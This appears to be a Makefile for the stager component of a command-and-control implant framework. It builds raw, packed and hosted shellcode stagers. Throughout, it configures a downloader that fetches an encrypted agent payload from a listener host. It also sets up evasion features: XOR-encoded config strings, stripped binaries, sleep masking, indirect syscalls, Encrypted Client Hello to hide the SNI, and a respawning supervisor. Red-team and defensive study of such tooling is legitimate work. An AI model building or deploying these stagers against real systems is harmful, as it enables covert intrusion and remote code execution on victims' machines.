# The stager ships as freestanding raw shellcode and as hosted SO/EXE formats.
# All C is built with the pinned zig toolchain shipped in the operator kit (see
# core/build.py install_zig) so the build never depends on a host compiler and
# is byte-stable everywhere. Override on the command line (e.g. `make CC=gcc`)
# for a custom toolchain.
#
# PIC stages (raw shellcode, downloader blob, unpack stub) link with -nostdlib
# and pin no target: no libc, no dynamic linker, no versioned ABI.
#
# Hosted SO/EXE formats link glibc dynamically so the dynamic linker maps libc
# and dynload.c can resolve dlopen/dlsym/dlclose. They target the oldest glibc
# that provides the symbols selected by DYNLOAD_MODE: 2.34 for the public
# dlopen (merged into libc in 2.34) and 2.17 for glibc-internal
# __libc_dlopen_mode.
CC = zig cc

# -fno-toplevel-reorder is a GCC-only flag that clang/zig cc reject, so only
# pass it to compilers that understand it.
CC_IS_CLANG := $(shell $(CC) --version 2>/dev/null | grep -qi clang && echo 1)
ifeq ($(CC_IS_CLANG),1)
TOPLEVEL_REORDER_FLAG =
else
TOPLEVEL_REORDER_FLAG = -fno-toplevel-reorder
endif

# Flags common to every stager translation unit. The freestanding PIC stages add
# -nostdlib (PIC_CFLAGS); the hosted SO/EXE formats add a versioned glibc target
# instead (HOSTED_CFLAGS) so the runtime maps libc.
COMMON_CFLAGS = -Wall -Wextra -Os -fno-builtin -fno-stack-protector -fPIC -I. -I../../c_agent/include -I../common -DC2_SYSCALL_GADGET_EXTERN \
								$(TOPLEVEL_REORDER_FLAG) -s -fno-ident -ffunction-sections -fdata-sections \
								-fno-asynchronous-unwind-tables -fvisibility=hidden

# Reusable C sources shared with the C agent (protocol, crypto, ELF loader,
# strings). The freestanding stager compiles them with -nostdlib; the hosted
# agent compiles the portable subset with libc.
C2_SRC = ../../c_agent/src

# The malasada builder prepends a fixed stage0 shellcode blob to the agent
# payload. Only that prefix needs to be executable; the appended payload stays
# read-only. core/build.py records the pinned stage0 size next to this Makefile
# because the installed operator bundle does not ship vendor/. A source
# checkout may instead read the vendored binary directly.
MALASADA_STAGE0_BIN ?= ../malasada/src/internal/stage0/stage0_linux_amd64.bin
-include malasada_stage0_len.mk
MALASADA_STAGE0_LEN ?= $(shell wc -c < $(MALASADA_STAGE0_BIN) 2>/dev/null || echo 0)
COMMON_CFLAGS += -DMALASADA_STAGE0_LEN=$(MALASADA_STAGE0_LEN)

# Debug support
ifdef DEBUG
	COMMON_CFLAGS += -DDEBUG
endif

# Optional lifecycle supervision: run the agent PIC in a sacrificial child
# process and cache its ephemeral identity key across restarts.
SUPERVISE ?= 0
ifeq ($(SUPERVISE),1)
	COMMON_CFLAGS += -DSUPERVISE=1
endif
SUPERVISE_SLEEP_MIN ?= 5
SUPERVISE_SLEEP_MAX ?= 30
COMMON_CFLAGS += -DSUPERVISE_SLEEP_MIN=$(SUPERVISE_SLEEP_MIN) -DSUPERVISE_SLEEP_MAX=$(SUPERVISE_SLEEP_MAX)

# Common linker flags. GNU ld's -Wl,-n (--nmagic) keeps sections tightly packed
# while leaving code/rodata read-only. lld (zig cc) implements neither --nmagic
# nor -Ttext-segment: it packs sections with stager_pic.ld and takes --image-base
# for the stage load address, so select a matching flag set per compiler.
ifeq ($(CC_IS_CLANG),1)
LDFLAGS_MAGIC =
PIC_LAYOUT = -Wl,-T,stager_pic.ld
STAGE0_BASE = -Wl,--image-base=0x10000000
STAGE1_BASE = -Wl,--image-base=0x0
# Hosted SO/EXE link glibc natively at the target ABI; no fixed base or static
# runtime. GLIBC_VERSION is chosen by DYNLOAD_MODE below.
HOSTED_TARGET = -target x86_64-linux-gnu.$(GLIBC_VERSION)
else
LDFLAGS_MAGIC = -Wl,-n
PIC_LAYOUT =
STAGE0_BASE = -Wl,-Ttext-segment=0x10000000
STAGE1_BASE = -Wl,-Ttext-segment=0x0
# A custom toolchain links against its own system glibc; nothing to pin.
HOSTED_TARGET =
endif

# Shared linker flags for the freestanding PIC stages. `-static` here only means
# "no dynamic linker"; -nostdlib on PIC_CFLAGS keeps the runtime out.
LDFLAGS_COMMON = -static -Wl,--gc-sections $(LDFLAGS_MAGIC) -Wl,--build-id=none -Wl,-z,noexecstack

# Hosted SO/EXE keep the default page-aligned multi-segment layout (distinct
# RX/RW LOADs) and link glibc. The executable is position-independent so the
# kernel applies ASLR and it looks like a normal hosted binary; the shared
# object is already ET_DYN.
HOSTED_LDFLAGS = -Wl,--gc-sections -Wl,--build-id=none -Wl,-z,noexecstack
HOSTED_EXE_LDFLAGS = $(HOSTED_LDFLAGS) -pie
HOSTED_EXE_CFLAGS = $(COMMON_CFLAGS) -fPIE $(HOSTED_TARGET)

# Specific linker flags
STAGE0_LDFLAGS = $(LDFLAGS_COMMON) $(PIC_LAYOUT) $(STAGE0_BASE)
STAGE1_LDFLAGS = $(LDFLAGS_COMMON) $(PIC_LAYOUT) $(STAGE1_BASE)
# The downloader is a position-independent blob mapped at an arbitrary address
# by the stub, so it links as its own stage at virtual address 0.
DL_LDFLAGS = $(STAGE1_LDFLAGS)

# Default configuration (can be overridden by environment variables)
DOWNLOAD_HOST ?= 127.0.0.1
DOWNLOAD_PORT ?= 8080
DOWNLOAD_PATH ?= /payload
DOWNLOAD_KEY ?= secret
export DOWNLOAD_HOST DOWNLOAD_PORT DOWNLOAD_PATH DOWNLOAD_KEY
export MODULE_PATH DOWNLOADER_MODULE_PATH
# A non-empty PAYLOAD_FILE selects embedded local loading; empty downloads.
PAYLOAD ?= $(if $(strip $(PAYLOAD_FILE)),local,download)
PAYLOAD_FILE ?=
MODULE_PATH ?= 
# Generate random XOR key per build
XOR_KEY_VALUE := $(shell python3 -c "import random; print(hex(random.randint(128, 255)))")
export XOR_KEY_VALUE

# XOR-encode config strings. Values are read from the environment, never
# interpolated into the Python program, so a quote or shell metacharacter in a
# build option cannot become code.
XOR_HOST := $(shell python3 -c 'import os; s=os.environ.get("DOWNLOAD_HOST",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')
XOR_PORT := $(shell python3 -c 'import os; s=os.environ.get("DOWNLOAD_PORT",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')
XOR_PATH := $(shell python3 -c 'import os; s=os.environ.get("DOWNLOAD_PATH",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')
XOR_KEY := $(shell python3 -c 'import os; s=os.environ.get("DOWNLOAD_KEY",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')
XOR_MODULE_PATH := $(shell python3 -c 'import os; s=os.environ.get("MODULE_PATH",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')
XOR_LIB_PATH := $(shell python3 -c 'import os; s=os.environ.get("DOWNLOADER_MODULE_PATH",""); k=int(os.environ["XOR_KEY_VALUE"],16); print(",".join(hex(ord(c)^k) for c in s)+",0x00" if s else "0x00")')

# Transport selection: which transport_*.c to compile.
# Built-in freestanding transports: http, tcp, udp (raw syscalls, no libc).
# Add your own transport_<name>.c and select it with TRANSPORT=<name>.
TRANSPORT ?= http
TRANSPORT_SRC = transport_$(TRANSPORT).c

# dynload symbol resolution strategy (see dynload.c). Both modes resolve only
# from libc.so.6.
#   public  = dlopen/dlsym/dlclose (glibc >= 2.34)
#   libc_dl = __libc_dlopen_mode/__libc_dlsym/__libc_dlclose (glibc < 2.34)
DYNLOAD_MODE ?= auto
ifeq ($(DYNLOAD_MODE), libc_dl)
  DYNLOAD_MODE_CFLAG = -DDYNLOAD_MODE=1
  # __libc_dlopen_mode/__libc_dlsym/__libc_dlclose have been in libc since
  # glibc 2.2; 2.17 is the oldest ABI the project supports.
  GLIBC_VERSION ?= 2.17
else ifeq ($(DYNLOAD_MODE), auto)
  DYNLOAD_MODE_CFLAG = -DDYNLOAD_MODE=2
  GLIBC_VERSION ?= 2.17
else
  DYNLOAD_MODE_CFLAG = -DDYNLOAD_MODE=0
  # Public dlopen/dlsym/dlclose moved from libdl.so.2 into libc.so.6 in 2.34.
  GLIBC_VERSION ?= 2.34
endif

# Dynamic symbol hash table preference (see dynload.c)
#   auto = DT_HASH then DT_GNU_HASH (default)
#   sysv = DT_HASH only
#   gnu  = DT_GNU_HASH only
HASH_STYLE ?= auto
ifeq ($(HASH_STYLE), sysv)
  HASH_STYLE_CFLAG = -DDYNLOAD_HASH_STYLE=1
else ifeq ($(HASH_STYLE), gnu)
  HASH_STYLE_CFLAG = -DDYNLOAD_HASH_STYLE=2
else
  HASH_STYLE_CFLAG = -DDYNLOAD_HASH_STYLE=0
endif

# Optional Encrypted Client Hello (ECH) for the libssl transport only.
# ECH hides the inner SNI behind the public_name of an ECHConfigList. It needs
# an OpenSSL that exports SSL_set1_ech_config_list (OpenSSL 4.0+); on older
# libssl the stager still builds and quietly falls back to normal TLS.
#   ECH=1                 compile ECH support in
#   ECH_CONFIG=<base64>   ECHConfigList from the front domain's DNS HTTPS RR:
#                           dig +short HTTPS cdn.example.com   (value after "ech=")
# See transport_libssl.c for the full guide.
ECH ?= 0
ECH_CONFIG ?=
ifeq ($(ECH),1)
  COMMON_CFLAGS += -DMALLEABLE_ENABLE_ECH=1
  COMMON_CFLAGS += -DMALLEABLE_ECH_CONFIG='"$(ECH_CONFIG)"'
endif

# Config options
COMMON_CFLAGS += $(DYNLOAD_MODE_CFLAG) $(HASH_STYLE_CFLAG)
COMMON_CFLAGS += -DCONFIG_XOR_KEY=$(XOR_KEY_VALUE)
# The downloader owns the listener address/key strings; local payloads compile
# all of that (and the transport) out.
ifneq ($(PAYLOAD),local)
COMMON_CFLAGS += -DENCODED_HOST="$(XOR_HOST)"
COMMON_CFLAGS += -DENCODED_PORT="$(XOR_PORT)"
COMMON_CFLAGS += -DENCODED_PATH="$(XOR_PATH)"
COMMON_CFLAGS += -DENCODED_KEY="$(XOR_KEY)"
COMMON_CFLAGS += -DENCODED_MODULE_PATH="$(XOR_MODULE_PATH)"
COMMON_CFLAGS += -DENCODED_LIB_PATH="$(XOR_LIB_PATH)"
endif

# Freestanding PIC stages never link a runtime or pin an ABI. Hosted SO/EXE
# stages link glibc at the ABI selected by DYNLOAD_MODE.
PIC_CFLAGS = $(COMMON_CFLAGS) -nostdlib
HOSTED_CFLAGS = $(COMMON_CFLAGS) $(HOSTED_TARGET)

# Granular source selection: compile only what the selected transport needs.
#   http/tcp/udp/libssl -> raw syscall sockets (net_utils.c)
#   libcurl/libssl      -> runtime dynamic loader (dynload.c)
# A transport can appear in both lists (libssl opens a raw TCP socket and then
# wraps it with OpenSSL loaded at runtime).
# New transports can extend these lists or add their own dependencies.
SOCKET_TRANSPORTS := http tcp udp libssl
DYNLOAD_TRANSPORTS := libcurl libssl

# Debug logging is compiled out in release builds; the shim has nothing to do.
DEBUG_SRC =
ifdef DEBUG
  DEBUG_SRC = $(C2_SRC)/freestanding/debug.c
endif

# Downloader stage: a separate PIC blob (its own virtual-address space at 0)
# that the stub maps, runs, then zeroes and unmaps. It holds the transports
# and the encoded listener config; the payload stays encrypted while in this
# blob, so no decryption code is needed here.
DL_SRCS = downloader.c syscalls_indirect.c $(C2_SRC)/freestanding/strings.c $(C2_SRC)/freestanding/system.c \
          $(C2_SRC)/freestanding/packer.c $(DEBUG_SRC)
ifneq ($(filter $(TRANSPORT),$(SOCKET_TRANSPORTS)),)
  DL_SRCS += $(C2_SRC)/freestanding/net_utils.c
endif
ifneq ($(filter $(TRANSPORT),$(DYNLOAD_TRANSPORTS)),)
  DL_SRCS += $(C2_SRC)/platform/linux/dynload.c
endif
DL_SRCS += $(TRANSPORT_SRC)

DL_TARGET = downloader
DL_BIN = downloader.bin
DL_BLOB_H = downloader_blob.h

# Payload acquisition provider. PAYLOAD is derived from PAYLOAD_FILE:
#   empty     -> download: build the downloader stage and its transport
#   non-empty -> local:    embed the prebuilt C agent PIC from PAYLOAD_FILE
ifeq ($(PAYLOAD),local)
  ifeq ($(filter clean,$(MAKECMDGOALS)),)
    ifeq ($(strip $(PAYLOAD_FILE)),)
      $(error PAYLOAD=local requires PAYLOAD_FILE=<prebuilt agent PIC>)
    endif
    ifeq ($(wildcard $(PAYLOAD_FILE)),)
      $(error PAYLOAD_FILE=$(PAYLOAD_FILE) not found)
    endif
  endif
  COMMON_CFLAGS += -DSTAGER_PAYLOAD_LOCAL=1
  LOCAL_PAYLOAD_H = local_payload.h
  STUB_DEPS = $(LOCAL_PAYLOAD_H)
else ifeq ($(PAYLOAD),download)
  STUB_DEPS = $(DL_BLOB_H)
else
  $(error PAYLOAD=$(PAYLOAD) is not supported; use download or local)
endif
STUB_DEPS += $(MASK_DEPS)

# Sleep-mask provider. mask.c is the contract glue; mask_<MASK>.c implements
# stager_mask_sleep(). Add mask_<name>.c and build with MASK=<name>.
MASK ?= xor
MASK_SRC = mask_$(MASK).c
MASK_DEPS = mask.h mask_ranges.h

# Stub stage: the tiny resident entry point that acquires the agent PIC and
# owns the agent lifecycle (including the supervisor). It owns decryption so
# that the parent can keep the payload ciphertext while each supervised child
# decrypts its own RX view. Download payloads link dynload.c for the shared
# loader context; local payloads compile it out entirely.
# The local payload path has no downloader and therefore no dynload context to
# initialise. The mask provider may use the maps parser (mask_xor does), but a
# custom provider can override MASK_EXTRA_SRC.
STUB_PAYLOAD_SRCS =
PAYLOAD_EXTRA_SRC =
MASK_EXTRA_SRC ?= $(C2_SRC)/freestanding/maps.c
ifneq ($(PAYLOAD),local)
  STUB_PAYLOAD_SRCS = $(C2_SRC)/platform/linux/dynload.c
else
  # Local payload acquisition wipes the embedded ciphertext using the maps
  # parser, regardless of which mask provider is selected.
  PAYLOAD_EXTRA_SRC = $(C2_SRC)/freestanding/maps.c
endif
STUB_SRCS = stub.c mask.c $(MASK_SRC) syscalls_indirect.c stager_state.c $(C2_SRC)/freestanding/strings.c \
            $(C2_SRC)/freestanding/system.c $(sort $(MASK_EXTRA_SRC) $(PAYLOAD_EXTRA_SRC)) \
            $(C2_SRC)/freestanding/rc4.c $(DEBUG_SRC) $(STUB_PAYLOAD_SRCS)

STAGE0_TARGET = stager
SHELLCODE = stager.bin
RAW_ELF = stager-raw.elf
SHARED_LIB = stager.so

# Self-unpacking (pluggable, mirrors the transport interface). Each unpacker
# has a stub (unpack_stub_<name>.c) and a matching packer (pack_<name>.py).
UNPACKER ?= rc4
UNPACK_DEPS = unpack.h
ifeq ($(UNPACKER),rc4)
  UNPACK_SRCS = unpack_stub_rc4.c $(C2_SRC)/freestanding/rc4.c
else ifeq ($(UNPACKER),lzss)
  UNPACK_SRCS = unpack_stub_lzss.c
  UNPACK_DEPS += lzss.h
else
  UNPACK_SRCS = unpack_stub_$(UNPACKER).c
endif
PACK_SCRIPT = pack_$(UNPACKER).py

STUB_ELF = unpack_stub.elf
STUB_BIN = unpack_stub.bin
PACKED = stager-packed.bin

.PHONY: all raw executable executable-target so packed test test-mask test-lzss clean FORCE

# Default target generates raw shellcode (.bin)
all: raw

# 1. Raw shellcode (.bin)
raw: $(SHELLCODE)

# Freestanding stage0 ELF used only as the objcopy source for the raw shellcode:
# it keeps the custom _start at offset 0 and the tight PIC layout, and links no
# runtime. The hosted executable is a separate artifact (see $(STAGE0_TARGET)).
$(RAW_ELF): $(STUB_SRCS) $(STUB_DEPS)
	$(CC) $(PIC_CFLAGS) $(STAGE0_LDFLAGS) -o $@ $(STUB_SRCS)

$(SHELLCODE): $(RAW_ELF)
	strip --strip-all --strip-debug --strip-unneeded -R .comment -R .note -R .note.gnu.build-id $(RAW_ELF)
	objcopy -O binary -j .init -j .text -j .rodata -j .data $(RAW_ELF) $@
	@echo "Shellcode generated at $(PWD)/$@"
	@wc -c $@

# 2. ELF Executable (stager)
# Hosted ELF: links glibc so the dynamic loader maps libc and dynload.c can
# resolve dl*. It uses the C runtime startup (glibc _start -> main), so the
# custom _start is compiled out and the default segment layout is used instead
# of stager_pic.ld.
executable: $(STAGE0_TARGET)

# Downloader blob: flat PIC binary + XOR-encrypted embedding header.
$(DL_TARGET): $(DL_SRCS)
	$(CC) $(PIC_CFLAGS) $(DL_LDFLAGS) -o $@ $(DL_SRCS)

$(DL_BIN): $(DL_TARGET)
	strip --strip-all --strip-debug --strip-unneeded -R .comment -R .note -R .note.gnu.build-id $(DL_TARGET)
	objcopy -O binary -j .init -j .text -j .rodata -j .data $(DL_TARGET) $@

$(DL_BLOB_H): $(DL_BIN)
	@python3 -c "import random; \
	key = [random.randint(0, 255) for _ in range(16)]; \
	data = open('$(DL_BIN)', 'rb').read(); \
	enc = bytes(b ^ key[i % 16] for i, b in enumerate(data)); \
	print('#ifndef DOWNLOADER_BLOB_H'); \
	print('#define DOWNLOADER_BLOB_H'); \
	print('static const unsigned char downloader_key[] = { ' + ', '.join(hex(b) for b in key) + ' };'); \
	print('static const unsigned int downloader_bin_len = ' + str(len(data)) + ';'); \
	print('static const unsigned char downloader_bin[] = { ' + ', '.join(hex(b) for b in enc) + ' };'); \
	print('#endif')" > $@

$(LOCAL_PAYLOAD_H): embed_payload.py pack_rc4.py pack_common.py FORCE
	python3 embed_payload.py "$(PAYLOAD_FILE)" $@

$(STAGE0_TARGET): $(STUB_SRCS) $(STUB_DEPS)
	$(CC) $(HOSTED_EXE_CFLAGS) -DSTAGER_LINKED_LIBC $(HOSTED_EXE_LDFLAGS) -o $@ $(STUB_SRCS)
	@echo "[+] Exported symbols in $(STAGE0_TARGET):"
	@nm $@ 2>/dev/null | grep ' [T|g] ' || readelf -W -s $@ 2>/dev/null | grep ' FUNC ' || true
	@strip --strip-all --strip-debug --strip-unneeded -R .comment -R .note -R .note.gnu.build-id $@ 2>/dev/null || true

# 3. Shared Library (.so)
so: $(SHARED_LIB)

$(SHARED_LIB): $(STUB_SRCS) $(STUB_DEPS)
	$(CC) $(HOSTED_CFLAGS) -DSTAGER_LINKED_LIBC -shared $(HOSTED_LDFLAGS) -o $@ $(STUB_SRCS)
	@echo "Shared library generated at $(PWD)/$@"
	@echo "[+] Exported symbols in $(SHARED_LIB):"
	@nm -D $@ 2>/dev/null | grep ' [T|g] ' || nm $@ 2>/dev/null | grep ' [T|g] ' || readelf -W -s $@ 2>/dev/null | grep ' FUNC ' || true
	@strip --strip-debug --strip-unneeded -R .comment -R .note -R .note.gnu.build-id $@ 2>/dev/null || true

# ---- mask stub test -----------------------------------------------------
# Build the mask stub as a shared object (a separate mapping from the test
# executable it masks) and verify the canary changes while masked and is
# restored afterwards.
MASK_TEST_LIB = tests/libmask_test.so
MASK_TEST_BIN = tests/test_mask
LZSS_TEST_BIN = tests/test_lzss

test: test-lzss test-mask

test-lzss: $(LZSS_TEST_BIN)
	./$(LZSS_TEST_BIN)

$(LZSS_TEST_BIN): tests/test_lzss.c lzss.h ../../c_agent/tests/test.h | tests
	$(CC) -O2 -I. -I../../c_agent/tests -o $@ tests/test_lzss.c

test-mask: $(MASK_TEST_LIB) $(MASK_TEST_BIN)
	./$(MASK_TEST_BIN)

$(MASK_TEST_LIB): mask.c $(MASK_DEPS) $(MASK_SRC) | tests
	$(CC) -O2 -fPIC -shared -DSTAGER_MASK_TEST -I. -I../../c_agent/include -o $@ mask.c $(MASK_SRC) $(MASK_EXTRA_SRC)

$(MASK_TEST_BIN): tests/test_mask.c | tests
	$(CC) -O2 -I. -o $@ tests/test_mask.c -ldl -pthread

tests:
	mkdir -p tests

FORCE:

# 4. Packed self-unpacking shellcode
packed: $(PACKED)

$(STUB_ELF): $(UNPACK_SRCS) $(UNPACK_DEPS) unpack_stub.ld
	$(CC) $(PIC_CFLAGS) $(LDFLAGS_COMMON) -Wl,-e,_start -Wl,-T,unpack_stub.ld -o $@ $(UNPACK_SRCS)

# Extract the stub as a single flat binary, preserving the vaddr layout
# (including alignment padding between sections).  The old approach of
# extracting each section individually with -j and concatenating with cat
# silently dropped inter-section alignment gaps, which corrupted the
# .unpack_header offset when .rodata was absent or differently-sized.
$(STUB_BIN): $(STUB_ELF)
	objcopy -O binary $(STUB_ELF) $@

$(PACKED): $(SHELLCODE) $(STUB_BIN) $(STUB_ELF)
	python3 $(PACK_SCRIPT) $(STUB_BIN) $(STUB_ELF) $(SHELLCODE) $(PACKED)
	@echo "Packed ($(UNPACKER)) shellcode generated at $(PWD)/$(PACKED)"
	@echo "unpacked: $$(wc -c < $(SHELLCODE)) bytes"
	@echo "packed:   $$(wc -c < $(PACKED)) bytes"

clean:
	rm -f $(STAGE0_TARGET) $(SHELLCODE) $(RAW_ELF) $(SHARED_LIB) \
		$(STUB_ELF) $(STUB_BIN) $(PACKED) $(MASK_TEST_LIB) $(MASK_TEST_BIN) \
		$(LZSS_TEST_BIN) \
		downloader downloader.bin downloader_blob.h local_payload.h *.o
